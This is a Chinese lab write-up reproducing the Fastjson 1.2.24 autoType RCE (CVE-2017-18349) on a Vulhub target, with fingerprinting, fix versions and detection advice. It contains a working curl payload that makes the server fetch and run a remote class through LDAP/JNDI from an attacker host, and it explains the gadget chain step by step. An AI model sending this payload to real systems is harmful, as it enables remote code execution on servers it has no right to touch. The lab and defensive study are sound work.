# Fastjson autoType 反序列化（CVE-2017-18349，1.2.24-rce）

> D17（2026-12-24）复现笔记。状态：RCE 已打通（payload 用户亲手发），根/字段 `@type` 位置差异实测。
> 原始证据在 [raw/](raw/)，索引见 [raw/evidence.md](raw/evidence.md)。复用 D15 的 LDAP/HTTP 下半场工具（`vulhub/log4j2/ldap_server.py`）。

## 1. 环境

| 项 | 值 |
|---|---|
| 靶场 | Vulhub `fastjson/1.2.24-rce`：Spring Boot `fastjsondemo.jar`，宿主端口 **8090** |
| Fastjson | **1.2.24**（白盒核实：jar 内 `BOOT-INF/lib/fastjson-1.2.24.jar`）——autoType 默认开启、无黑名单检查 |
| 目标 JDK | OpenJDK **1.8.0_102**（< 8u191，允许 JNDI 远程加载类——和 Log4j2 复现同一前提） |
| 应用形态 | `FastJsonHttpMessageConverter` 把 POST body 绑定到 `User.class`（`JSONController.setUser(@RequestBody User)`，辅助会话拆 jar 白盒证实；栈证据见 raw/app-error-messages.txt）；异常消息直接回显给客户端（信息泄露） |
| 攻击机 | Kali `192.168.56.103`，服务：HTTP 8000 + LDAP 1389 |

```bash
cd D:\Dev\vulhub\fastjson\1.2.24-rce && docker compose up -d
```

## 2. 指纹

- **正常基线**：`POST {"name":"hello","age":20}` → 200，原样回显字段（[raw/baseline.json](raw/baseline.json)）——用户 JSON 直接进解析器
- **`{"@type":` 报错特征**：`{"@type":"com.nonexistent.Foo"}` → 500 `"type not match"`（[raw/fingerprint-probe.json](raw/fingerprint-probe.json)）——这是 Fastjson 自己的异常文案，普通 JSON 库遇到未知字段要么忽略要么报别的错
- **报错文案 = 版本预言机**：`type not match`（本时代，根 `@type` 兼容检查）｜ `autoType is not support`（≥ 1.2.25，autoType 默认关）｜ safeMode 相关文案（≥ 1.2.68）。一条探针粗判版本
- **信息泄露**：500 响应的 `message` 字段直接吐内部异常——本身就是一项发现
- 白盒：`unzip -l fastjsondemo.jar | grep fastjson` 看版本

## 3. 利用

工具复用：[Exploit17.java](Exploit17.java)（static 块 `touch /tmp/d17-success`，`--release 8` 编译）+ D15 的 `ldap_server.py`（LDAP 1389 应答 Reference，codebase 指向 HTTP 8000）——**和 Log4j2 共享同一个下半场**（JNDI → 远程类加载 → static 块），变的只是入口。

**入口差异（本次最关键的实验）**：

| `@type` 位置 | 走哪条代码路径 | 结果 |
|---|---|---|
| 根对象平铺 `{"@type":"com.sun.rowset.JdbcRowSetImpl",...}` | User 的 `JavaBeanDeserializer`，对 `@type` 做**类型兼容检查**（expectClass：必须是 User） | `type not match`，实例化都没发生，LDAP 无连接 |
| 字段位置：官方 README 真实形状 `{"b":{...}}`（未知字段）；实测已知字段 `"name":{...}` 同样能通 | 字段值走通用解析分支，无 expectClass，1.2.24 无黑名单 | `JdbcRowSetImpl` 被实例化 → 副作用触发 → RCE |

> 更正记录：最初按「直觉里官方 PoC 的样子」发根位置平铺 payload 撞墙，随后误以为「官方 PoC 在这套环境失效」。核对官方原文后确认：官方本来就是 `{"b":{...}}` 嵌套 + marshalsec RMI，天然适配这个入口。**教训：改 PoC 位置之前，先核对官方原文的实际形状。**

**打通的 payload**（[raw/rce-response.json](raw/rce-response.json)，用户执行）：

```bash
curl -sS -X POST -H "Content-Type: application/json" \
  --data '{"name":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://192.168.56.103:1389/Exploit17","autoCommit":true},"age":20}' \
  http://192.168.56.1:8090/ | tee ~/pt/D17/rce-response.json
```

**链路分解**：

1. autoType 按 `@type` 实例化 `com.sun.rowset.JdbcRowSetImpl`（JDK 自带类，无需目标带三方库）
2. `setDataSourceName("ldap://…")` 存下我们的 LDAP 地址
3. `setAutoCommit(true)` 是**引信**：首次设置触发 `connect()` → 对 dataSourceName 做 JNDI lookup
4. 我们的 LDAP 回 Reference（codebase=HTTP 8000，类名 Exploit17）
5. JDK 8u102 下载加载 `Exploit17.class` → static 块 → `/tmp/d17-success`（06:41:21 UTC，root）
6. 响应里的 `set property error, autoCommit` 是**事后残留异常**（对象塞回 String 字段失败）——报错≠没执行，成败只看落地文件

## 4. 修复

版本线（本环境是第一格）：

| 版本 | 变化 |
|---|---|
| ≤ 1.2.24 | autoType 默认开、无检查 → 本 lab |
| 1.2.25 | autoType 默认关 + `checkAutoType` **黑名单**（已知 gadget 类名） |
| 1.2.47 | 黑名单被 **cache bypass** 绕过（`java.lang.Class` 缓存投毒，autoType 关着也能打）——Vulhub 有独立 lab，后续可做 |
| 1.2.48 | 修 cache bypass |
| 1.2.68 | 引入 **SafeMode**（`-Dfastjson.parser.safeMode=true`）：彻底禁用 autoType——代价是业务里合法的 `@type` 也失效，需先确认业务不用 |
| 1.2.83 | 修 expectClass 绕过（CVE-2022-25845），1.x 的安全终点 |
| fastjson2 | 重写，默认不含 autoType 风险 |

- **safeMode** 是「关功能」的止血，**升级到 1.2.83+/fastjson2** 才是修复；黑名单时代的多个绕过（1.2.47 等）证明靠拦名单挡不住
- 自查：`unzip -l app.jar | grep fastjson` 看版本；源码 grep `@type`、`ParserConfig.setAutoTypeSupport`
- 本 lab 附带发现：异常消息回显给客户端——修复时顺带关掉（`server.error.include-message=never`）

## 5. 检测

- **访问日志**：POST body 含 `"@type"`（重点 `com.sun.rowset`、`dataSourceName`、`autoCommit`）；JSON 里出现 Java 类名
- **报错指纹**：`type not match` / `autoType is not support` / safeMode 文案可粗判版本线
- **主机侧**：Java 进程异常子进程（`touch`、反弹 shell）；`/tmp` 陌生文件；向外的 LDAP/RMI 连接（1389/1099）
- **白盒**：jar 版本 + 应用是否把异常消息回显给客户端

## 复现时间线（UTC）

| 时间 | 事件 |
|---|---|
| 06:15 | 基线：正常 JSON → 200 回显 |
| 06:22 | 指纹探针：不存在的 `@type` → `type not match`（Fastjson 特征） |
| 06:30 | 用户发根位置 `@type` JdbcRowSetImpl → `type not match`（类型兼容检查拦下，链断在解析） |
| 06:33 | 陪练诊断：字段位置 `@type` → RCE（`/tmp/d17-success` 落地后已清场，保证正式证据归属用户轮次） |
| 06:41 | 用户正式发字段位置 payload → **`/tmp/d17-success` root 落地**（与响应时间戳对齐） |
